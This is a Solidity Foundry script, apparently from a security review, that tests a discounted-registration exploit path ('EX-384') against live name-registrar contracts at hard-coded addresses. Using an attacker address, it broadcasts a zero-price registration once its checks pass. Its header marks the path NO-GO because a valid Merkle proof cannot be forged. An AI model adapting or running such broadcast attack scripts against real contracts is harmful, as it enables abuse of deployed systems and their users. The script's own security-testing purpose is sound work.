// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function startBroadcast() external;
    function stopBroadcast() external;
    function envAddress(string calldata) external view returns (address);
    function envString(string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
    function parseBytes(string calldata) external pure returns (bytes memory);
}

struct DiscountDetails {
    bool active;
    address discountValidator;
    bytes32 key;
    uint256 discount;
}

interface IBaseRegistrar {
    function controllers(address) external view returns (bool);
    function isAvailable(uint256) external view returns (bool);
    function nameExpires(uint256) external view returns (uint256);
}

interface IEARegistrarController {
    struct RegisterRequest {
        string name;
        address owner;
        uint256 duration;
        address resolver;
        bytes[] data;
        bool reverseRecord;
    }
    function prices() external view returns (address);
    function discounts(bytes32) external view returns (DiscountDetails memory);
    function registerPrice(string calldata name, uint256 duration) external view returns (uint256);
    function discountedRegisterPrice(string calldata name, uint256 duration, bytes32 key) external view returns (uint256);
    function discountedRegister(RegisterRequest calldata request, bytes32 discountKey, bytes calldata validationData)
        external
        payable;
    function discountedRegistrants(address) external view returns (bool);
}

interface ICBIdDiscountValidator {
    function root() external view returns (bytes32);
    function isValidDiscountRegistration(address claimer, bytes calldata validationData) external view returns (bool);
}

/// @notice EX-384 conditional path. NO-GO at live state because the caller needs a current-root Merkle proof
///         that cannot be forged or generated permissionlessly. Script aborts unless the proof validates.
/// Env: ATTACKER_ADDRESS, NAME, MERKLE_PROOF (hex of abi.encode(bytes32[] proof)), optional DURATION,
/// DISCOUNT_KEY, BASE_RPC_URL.
contract DiscountedRegister {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant BASE_REGISTRAR = 0x03c4738Ee98aE44591e1A4A4F3CaB6641d95DD9a;
    address constant EA = 0xd3e6775Ed9B7dC12B205C8E608Dc3767B9e5eFdA;
    address constant OLD_ORACLE = 0x46114792Cc08Baf79006f25Ec9eE23AC64e119ca;
    address constant CBID_OLD_VALIDATOR = 0x6E89d99643DB1223697C77A9F8B2Cb07E898e743;
    bytes32 constant KEY = 0xf5f55dcafd77c74cf5ff621cd6531daacd008302c7462bf9e7cda1cf2df6ed42;

    function run() external {
        address attacker = vm.envAddress("ATTACKER_ADDRESS");
        string memory name = vm.envString("NAME");
        uint256 duration = vm.envOr("DURATION", uint256(365 days));
        bytes memory proof = vm.parseBytes(vm.envString("MERKLE_PROOF"));
        require(proof.length > 0, "MERKLE_PROOF required");

        require(IBaseRegistrar(BASE_REGISTRAR).controllers(EA), "EA no longer controller");
        require(IEARegistrarController(EA).prices() == OLD_ORACLE, "EA oracle changed");
        DiscountDetails memory d = IEARegistrarController(EA).discounts(KEY);
        require(d.active && d.discountValidator == CBID_OLD_VALIDATOR, "discount changed");
        require(IBaseRegistrar(BASE_REGISTRAR).isAvailable(uint256(keccak256(bytes(name)))), "name not available");
        require(
            ICBIdDiscountValidator(CBID_OLD_VALIDATOR).isValidDiscountRegistration(attacker, proof),
            "proof invalid for attacker"
        );
        uint256 price = IEARegistrarController(EA).discountedRegisterPrice(name, duration, KEY);
        require(price == 0, "unexpected nonzero price - review before broadcast");

        vm.startBroadcast();
        bytes[] memory data = new bytes[](0);
        IEARegistrarController.RegisterRequest memory req = IEARegistrarController.RegisterRequest({
            name: name,
            owner: attacker,
            duration: duration,
            resolver: address(0),
            data: data,
            reverseRecord: false
        });
        IEARegistrarController(EA).discountedRegister{value: price}(req, KEY, proof);
        vm.stopBroadcast();
    }
}
